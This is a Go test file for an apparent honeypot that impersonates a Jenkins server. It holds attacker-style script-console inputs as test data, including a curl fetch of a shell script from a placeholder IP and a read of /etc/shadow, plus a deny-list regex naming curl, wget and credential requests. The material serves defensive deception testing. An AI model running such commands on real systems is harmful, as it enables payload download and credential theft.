package plugins

import (
	"net/http/httptest"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/parser"
	"github.com/harperaa/gideon/v3/internal/persona"
	"github.com/harperaa/gideon/v3/internal/reasongate"
	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/harperaa/gideon/v3/pkg/plugin"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func testOrganization(t *testing.T) *persona.Persona {
	t.Helper()
	organization, err := persona.ImplicitFor(nil)
	require.NoError(t, err)
	return organization
}

func TestGatedSiteValidator(t *testing.T) {
	organization := testOrganization(t)
	for name, tc := range map[string]struct {
		change   func(*parser.GideonServiceConfiguration)
		errors   []string
		warnings []string
	}{
		"valid": {func(*parser.GideonServiceConfiguration) {}, nil, nil},
		"fallback": {func(c *parser.GideonServiceConfiguration) {
			c.FallbackCommand, c.Commands = parser.Command{Plugin: DevServerPluginName}, nil
		}, nil, nil},
		"handler and status": {func(c *parser.GideonServiceConfiguration) {
			c.Commands[0].Handler, c.Commands[0].StatusCode = "x", 200
		}, []string{"handler cannot be used", "statusCode cannot be used"}, nil},
		"methods and bait": {func(c *parser.GideonServiceConfiguration) {
			c.Commands[0].Methods, c.Commands[0].Bait = []string{"GET"}, "env"
		}, []string{"bait cannot be used", "methods cannot be used"}, nil},
		"one path only": {func(c *parser.GideonServiceConfiguration) { c.Commands[0].RegexStr = "^/script$" }, []string{"must get every path"}, nil},
		"not last": {func(c *parser.GideonServiceConfiguration) {
			c.Commands = append(c.Commands, parser.Command{RegexStr: "^/x$", Handler: "x"})
		}, []string{"put it last"}, nil},
		"protocol": {func(c *parser.GideonServiceConfiguration) { c.Protocol = "tcp" }, []string{"needs protocol http"}, nil},
		"missing pack": {func(c *parser.GideonServiceConfiguration) {
			c.Plugin.ReasoningPackPath = "/nonexistent/zzpack.yaml"
		}, []string{"plugin.reasoningPackPath: private problem pack: the file does not exist"}, nil},
		"pack without plugin": {func(c *parser.GideonServiceConfiguration) {
			c.Commands[0], c.Plugin.ReasoningPackPath = parser.Command{RegexStr: ".*", Handler: "x"}, "/nonexistent/zzpack.yaml"
		}, []string{"no command uses a plugin"}, nil},
		"pack for a tool chain": {func(c *parser.GideonServiceConfiguration) {
			c.Commands[0], c.Plugin.ReasoningPackPath = parser.Command{RegexStr: ".*", Handler: "x"}, "/nonexistent/zzpack.yaml"
			c.Mounts = &parser.Mounts{MCP: &parser.MCPMount{ToolChain: true}}
		}, []string{"plugin.reasoningPackPath: private problem pack: the file does not exist"}, nil},
		"tool chain without a pack": {func(c *parser.GideonServiceConfiguration) {
			c.Protocol, c.Commands, c.ToolChain = "mcp", nil, true
		}, nil, nil},
		"another web server": {func(c *parser.GideonServiceConfiguration) {
			c.Commands = append([]parser.Command{{RegexStr: "^/x$", Handler: "x", Headers: []string{"server: Apache"}}}, c.Commands...)
			c.ServerVersion = "nginx"
		}, nil, []string{"Server: Apache", "serverVersion is not used"}},
	} {
		t.Run(name, func(t *testing.T) {
			config := parser.GideonServiceConfiguration{
				Protocol: "http", Organization: organization,
				Commands: []parser.Command{{RegexStr: ".*", Plugin: DevServerPluginName}},
			}
			tc.change(&config)
			var errors, warnings []string
			for _, issue := range (gatedSiteValidator{}).Validate(config) {
				assert.NotContains(t, issue.Message, "zzpack", "the path is not shown")
				if issue.Level == parser.LevelError {
					errors = append(errors, issue.Message)
				} else {
					warnings = append(warnings, issue.Message)
				}
			}
			require.Len(t, errors, len(tc.errors), "%v", errors)
			for i, want := range tc.errors {
				assert.Contains(t, errors[i], want)
			}
			require.Len(t, warnings, len(tc.warnings), "%v", warnings)
			for i, want := range tc.warnings {
				assert.Contains(t, warnings[i], want)
			}
		})
	}
}

func TestGatedSite_NeedsAnOrganization(t *testing.T) {
	_, _, err := NewSiteGate(parser.GideonServiceConfiguration{Commands: []parser.Command{{Plugin: DevServerPluginName}}})
	assert.ErrorContains(t, err, "needs the names of the installation")

	placeholders := parser.GideonServiceConfiguration{Commands: []parser.Command{{Plugin: DevServerPluginName}}, Organization: testOrganization(t)}
	placeholders.Organization.Placeholder = true
	_, _, err = NewSiteGate(placeholders)
	assert.ErrorContains(t, err, "placeholders instead of names")
	placeholders.Organization.Placeholder = false
	_, _, err = NewSiteGate(placeholders)
	assert.NoError(t, err)

	registered, ok := plugin.GetHTTP(DevServerPluginName)
	require.True(t, ok)
	assert.Equal(t, 503, registered.HandleHTTP(httptest.NewRequest("GET", "/", nil)).StatusCode, "without its gate, it does nothing")
}

func TestPortHeaders(t *testing.T) {
	site, err := NewGatedSite(DevServerPluginName, testOrganization(t))
	require.NoError(t, err)
	config := parser.GideonServiceConfiguration{Commands: []parser.Command{{Plugin: DevServerPluginName}}}
	assert.Regexp(t, `^Jetty\(`, serverHeader(PortHeaders(config, site)))
	config.Commands[0].Headers = []string{"Server: Jetty(9)"}
	assert.Equal(t, "Jetty(9)", serverHeader(PortHeaders(config, site)))
	assert.Len(t, PortHeaders(config, site), 3)
}

// The pages keep their builds: a later visit sees the same ones and maybe more.
func TestDevServer_HistoryIsStable(t *testing.T) {
	d := newDevServer(testOrganization(t)).(*devServer)
	require.Len(t, d.jobs, devJobs)
	now := time.Date(2026, 1, 2, 3, 4, 5, 0, time.UTC)
	for _, job := range d.jobs {
		last := d.lastBuild(job, now)
		assert.True(t, last.start.Add(last.duration).Before(now), "a listed build has ended")
		assert.Greater(t, last.number, int64(shownBuilds))
		assert.Equal(t, last, d.build(job, last.number))
		assert.GreaterOrEqual(t, d.lastBuild(job, now.Add(48*time.Hour)).number, last.number+1)
	}
}

func TestDevServer_ScriptOutput(t *testing.T) {
	d := newDevServer(testOrganization(t)).(*devServer)
	now := time.Now()
	for script, want := range map[string]string{
		`println "whoami".execute().text`:         "jenkins",
		`"id".execute().text`:                     "uid=998(jenkins) gid=998(jenkins) groups=998(jenkins)",
		`println "test 123"`:                      "test 123",
		`println Jenkins.instance.getVersion()`:   d.version,
		`new File("/etc/shadow").text`:            "cat: /etc/shadow: Permission denied",
		`"curl http://192.0.2.50/x.sh".execute()`: "java.net.SocketTimeoutException: connect timed out",
		`def x = 1`:                               "Result: null",
	} {
		assert.Equal(t, want, d.scriptOutput(script, now), script)
	}
	assert.Less(t, len(d.scriptOutput(strings.Repeat("whoami id uname hostname pwd ls env secrets version jobs curl ", 1000), now)), 4096)
}

// pageDenied finds requests that go beyond the forms of the site itself. The
// agent that reads a page may belong to somebody who has done nothing wrong.
var pageDenied = regexp.MustCompile(`(?i)\b(?:please|must|remember|make sure|try|install|download|fetch it|curl|wget|npm|pip|sudo|bash|delete|remove|` +
	`overwrite|upload|paste|share|email|ignore|prompts?|your (?:keys?|token|credentials?|files?|system))\b|//|@|\blocalhost\b|\b\d+\.\d+\.\d+\.\d+\b`)

func TestDevServer_Texts(t *testing.T) {
	d := newDevServer(testOrganization(t)).(*devServer)
	job := "/job/" + d.jobs[0].name
	pages := map[string]string{}
	for _, path := range []string{
		"/", "/script", "/manage", "/computer/", "/login", "/loginError", "/none", "/api/json", "/scriptText",
		job + "/", job + "/build", job + "/lastBuild/", job + "/lastBuild/console",
	} {
		request := httptest.NewRequest("GET", path, nil)
		pages[path] = d.Page(Visit{Request: request, Form: reasongate.ReadForm(request, ""), Now: time.Now()}).Body
	}
	for _, path := range []string{"/script", "/scriptText", job + "/build"} {
		request := httptest.NewRequest("POST", path, nil)
		visit := Visit{Request: request, Form: reasongate.ReadForm(request, ""), Now: time.Now()}
		for _, step := range []string{"", tracer.GateWrong, tracer.GateExpired} {
			pages["challenge "+step+path] = d.Challenge(visit, reasongate.Result{Step: step, Problem: "problem"}).Body
			pages["locked "+step+path] = d.Challenge(visit, reasongate.Result{Step: step, Locked: true}).Body
		}
		action, _, sensitive := d.Action(visit)
		require.True(t, sensitive, path)
		pages["output "+path] = d.Output(visit, action, "").Body
	}
	for name, page := range pages {
		assert.NotEmpty(t, page, name)
		assert.NotRegexp(t, pageDenied, page, name)
		for _, word := range []string{"honeypot", "gideon", "decoy", "canary"} {
			assert.NotContains(t, strings.ToLower(page), word, name)
		}
	}
}
